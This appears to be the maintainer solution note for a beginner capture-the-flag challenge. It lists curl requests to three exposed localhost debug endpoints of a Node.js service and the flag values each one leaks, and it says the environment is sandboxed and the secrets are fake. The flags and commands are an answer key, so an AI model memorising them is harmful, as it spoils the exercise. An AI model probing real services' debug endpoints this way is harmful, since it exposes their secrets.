# Maintainer notes

## Solution

``` bash
curl -s http://127.0.0.1:8080/debug/config
curl -s http://127.0.0.1:8080/debug/logs
curl -s http://127.0.0.1:8080/debug/users
```

-   `debug-config`: `HACKIN{c5b6ca4f29a1555b18c31cc287608854}`, in `config.paymentKey`.
-   `debug-logs`: `HACKIN{ee90f96f42bd1af12e54bf11de900332}`, in a line of the log.
-   `debug-users`: `HACKIN{dd0050b5128f07a274b296e2667a7296}`, in the administrator's `note`.

## Security note

The keys, tokens, and notes are made up. The service listens on 127.0.0.1 in
the container, with a read-only root filesystem, no capabilities, and no network
route. The defensive partner `beginner-nodejs-debug-endpoints-001` covers the repair.
